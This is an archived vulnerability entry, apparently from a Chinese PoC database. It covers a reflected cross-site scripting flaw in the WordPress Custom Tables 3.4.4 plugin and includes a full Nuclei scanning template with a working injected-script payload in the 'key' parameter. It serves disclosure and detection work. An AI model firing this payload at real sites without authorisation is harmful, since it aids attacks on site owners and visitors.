---
title: 'wp-custom-tables-xss: WordPress Custom Tables 3.4.4 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Custom Tables
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-custom-tables-xss.yaml
biupoc_url: https://poc.biu.life/ti/If4qG4VyrxUoy6l_vvxMShl5Xoi3P04JmiqIfrBTtrFFOxdqPVLGFfuJ-V5jxstJXcHQIklqYdK_Ib0qJT0zq08xUFAad27TXP42R9hBQMXhdvoFXAFf65ic-g
references:
- https://github.com/daffainfo/my-nuclei-templates/blob/main/wp-custom-tables-xss.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-custom-tables-xss.yaml
- https://www.securitylab.ru/vulnerability/426699.php
- https://patchstack.com/database/Wordpress/Plugin/custom-database-tables/vulnerability/wordpress-custom-database-tables-plugin-2-1-34-reflected-cross-site-scripting-xss-vulnerability
- https://solidwp.com/blog/wordpress-vulnerability-report-june-19-2024/
---

# wp-custom-tables-xss: WordPress Custom Tables 3.4.4 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/If4qG4VyrxUoy6l_vvxMShl5Xoi3P04JmiqIfrBTtrFFOxdqPVLGFfuJ-V5jxstJXcHQIklqYdK_Ib0qJT0zq08xUFAad27TXP42R9hBQMXhdvoFXAFf65ic-g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Custom Tables
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Custom Tables 3.4.4 plugin contains a cross-site scripting vulnerability via the key parameter.

## PoC

```yaml
id: wp-custom-tables-xss

info:
  name: WordPress Custom Tables 3.4.4 - Cross-Site Scripting
  author: daffainfo
  severity: high
  description: WordPress Custom Tables 3.4.4 plugin contains a cross-site scripting vulnerability via the key parameter.
  reference:
    - https://wpscan.com/vulnerability/211a4286-4747-4b62-acc3-fd9a57b06252
    - https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-custom-tables-key-parameter-cross-site-scripting-3-4-4/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    max-request: 2
  tags: wpscan,wordpress,xss,wp-plugin,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /wp-content/plugins/custom-tables/readme.txt HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        internal: true
        words:
          - 'custom tables'
          - 'Tags:'
        condition: and

  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/custom-tables/iframe.php?s=1&key=%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "</script><script>alert(document.domain)</script>"
        part: body

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a0047304502210097309669274042f121c75dffb36a3528b579a4b7f51b929ee02a3f853e9e7fac02203ef98a4ff9fbb4473a45aab0a6353ff1f666f16bda2dd08add7e8c96ad096d8f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-custom-tables-xss-wordpress-custom-tables-3-4-4-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-custom-tables-xss-wordpress-custom-tables-3-4-4-cross-site-scripting.yaml)


## 参考链接

- https://github.com/daffainfo/my-nuclei-templates/blob/main/wp-custom-tables-xss.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-custom-tables-xss.yaml
- https://www.securitylab.ru/vulnerability/426699.php
- https://patchstack.com/database/Wordpress/Plugin/custom-database-tables/vulnerability/wordpress-custom-database-tables-plugin-2-1-34-reflected-cross-site-scripting-xss-vulnerability
- https://solidwp.com/blog/wordpress-vulnerability-report-june-19-2024/
